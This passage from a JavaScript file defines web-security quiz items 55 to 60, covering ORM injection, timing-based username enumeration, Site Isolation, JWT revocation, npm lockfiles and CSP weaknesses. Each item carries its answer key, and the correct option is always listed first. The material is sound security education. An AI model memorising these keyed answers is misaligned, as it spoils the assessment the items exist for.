    'Cache Poisoning serves attacker content to victims; Cache Deception tricks caches into storing victim private content for the attacker. Fix by setting `Cache-Control: no-store, private` on authenticated responses and rejecting trailing path confusion.'),

  mk(55, 'SQLite/ORM Injection Nuance', 'Very Hard',
    'An engineer migrates to an ORM (like Sequelize or Hibernate) and assumes SQL injection is now impossible. Which ORM usage pattern STILL introduces SQL injection?',
    [
      'Using raw query escape hatches (`sequelize.query("... " + input)`, `Literal()`, or unsafe HQL/JPQL string concatenation) instead of bound parameters',
      'Defining primary keys as integers',
      'Enabling connection pooling',
      'Using `SELECT` with `WHERE` bound parameters',
    ], 0,
    'ORMs protect standard parameterized methods, but raw SQL/HQL escape hatches reintroduce injection whenever user input is concatenated.'),

  mk(56, 'Side-Channel Timing in Auth', 'Very Hard',
    'A login API hashes the input password with Argon2id ONLY if the username exists in the database, returning immediately in 2ms if the username is not found (vs. 180ms if found). What vulnerability does this create?',
    [
      'Timing-based username enumeration—even if both cases return the exact same "Invalid credentials" text message',
      'SQL injection',
      'Remote Code Execution',
      'Buffer Overflow',
    ], 0,
    'To prevent timing-based account enumeration, perform a dummy Argon2id/bcrypt hash comparison even when the username does not exist so both branches take uniform time.'),

  mk(57, 'WASM & Browser Sandboxing', 'Very Hard',
    'Why did modern browsers introduce Site Isolation (placing different origins in separate OS processes) after Spectre?',
    [
      'Same-process cross-origin memory could be read via Spectre speculative-execution side channels; process-per-site isolation uses OS virtual memory boundaries so malicious JS cannot speculatively read another site\'s cookies or DOM',
      'Site Isolation doubles JavaScript execution speed',
      'Site Isolation replaces TLS certificates',
      'Site Isolation disables cookies on all sites',
    ], 0,
    'Process-level Site Isolation ensures that even if Spectre leaks memory inside a renderer process, that process only holds data from a single web origin.'),

  mk(58, 'JWT Key Management', 'Very Hard',
    'An application uses stateless JWTs with a 24-hour expiration. A user reports their laptop stolen and clicks "Sign out all devices". Why does simply deleting the cookie in the browser NOT revoke the stolen JWT, and what architectural pattern solves this?',
    [
      'Stateless JWTs remain cryptographically valid until `exp`; solving revocation requires short-lived access tokens (5–15 min) paired with server-tracked refresh tokens (or a Redis token denylist/session version check)',
      'JWTs automatically expire when a laptop closes its lid',
      'Changing the user\'s display name revokes all JWTs',
      'Base64-encoding the JWT twice enables instant revocation',
    ], 0,
    'Pure stateless JWTs cannot be revoked individually without server-side state; short access TTLs + revocable refresh tokens (with rotation & reuse detection) provide both scalability and revocation.'),

  mk(59, 'Supply Chain & Lockfiles', 'Very Hard',
    'Why should CI/CD production builds run `npm ci` (using `package-lock.json` integrity hashes) instead of `npm install`?',
    [
      '`npm ci` installs exact locked dependency versions and verifies SHA-512 integrity hashes from `package-lock.json`, preventing unexpected malicious minor/patch updates from slipping into builds',
      '`npm ci` encrypts the final JavaScript bundle',
      '`npm ci` skips running TypeScript compilation',
      '`npm ci` disables all third-party packages',
    ], 0,
    'Deterministic lockfile builds with cryptographic integrity verification prevent silent upstream version drift and reduce supply-chain hijack risk.'),

  mk(60, 'CSP Bypass', 'Very Hard',
    'A site sets `Content-Security-Policy: script-src \'self\' https://cdn.example.com \'unsafe-eval\'`. Why is this CSP significantly weakened against XSS?',
    [
      '`\'unsafe-eval\'` permits `eval()` / `new Function()`, and if `cdn.example.com` hosts JSONP endpoints or Angular/Vue libraries, attackers can chain script gadgets to execute arbitrary JS despite the CSP',
      'CSP does not work over HTTPS',
      '`\'self\'` allows every domain on the internet',
      'Browsers ignore `script-src` when `https://` is included',
    ], 0,
    'Strong modern CSP uses `\'strict-dynamic\'` with per-request cryptographic nonces and avoids `\'unsafe-inline\'`, `\'unsafe-eval\'`, and broad CDN host allowlists.'),
];
